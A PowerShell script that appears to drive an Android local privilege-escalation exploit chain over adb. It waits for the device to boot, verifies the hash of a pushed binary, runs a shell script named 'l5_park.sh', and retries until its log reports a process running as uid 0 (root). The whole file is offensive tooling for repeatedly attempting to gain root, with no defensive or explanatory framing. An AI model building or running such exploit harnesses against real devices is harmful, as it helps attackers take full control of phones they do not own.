# Round 104: run the park chain until one sample survives, then report.
# A surviving sample prints "L5 park: uid 0" (L5) or "child uid = N" (clean miss).
param([int]$Attempts = 8)
$ErrorActionPreference = 'Continue'
$adb = 'adb'
$md5 = '1152260d7de88d99a41458a4f76938db'

function Wait-Boot {
    for ($i = 0; $i -lt 60; $i++) {
        $d = (& $adb devices 2>$null) -join ' '
        if ($d -match "`tdevice") {
            $b = (& $adb shell getprop sys.boot_completed 2>$null) -join ''
            if ($b -match '1') { Start-Sleep -Seconds 4; return $true }
        }
        Start-Sleep -Seconds 5
    }
    return $false
}

for ($n = 1; $n -le $Attempts; $n++) {
    if (-not (Wait-Boot)) { Write-Output "attempt ${n}: device never booted"; break }
    $got = (& $adb shell "md5sum /data/local/tmp/glkMT" 2>$null) -join ''
    if ($got -notmatch $md5) {
        Write-Output "attempt ${n}: md5 mismatch -> re-push needed"
        break
    }
    $null = & $adb shell "sh /data/local/tmp/l5_park.sh" 2>&1
    Start-Sleep -Seconds 2
    $log = (& $adb shell "cat /data/local/tmp/l5_r114.log 2>/dev/null" 2>$null) -join "`n"
    if ($log -match 'L5 park: uid 0') {
        Write-Output "attempt ${n}: *** L5 REACHED (uid 0, parked) ***"
        break
    }
    if ($log -match 'VICTIM IS uid 0') {
        Write-Output "attempt ${n}: *** L5 (victim uid 0 and alive) ***"
        break
    }
    $uid = [regex]::Matches($log, 'child uid = \d+') | Select-Object -Last 1
    if ($uid) {
        Write-Output ("attempt ${n}: clean miss (" + $uid.Value + ")")
        continue
    }
    Write-Output "attempt ${n}: no verdict (chain died)"
}
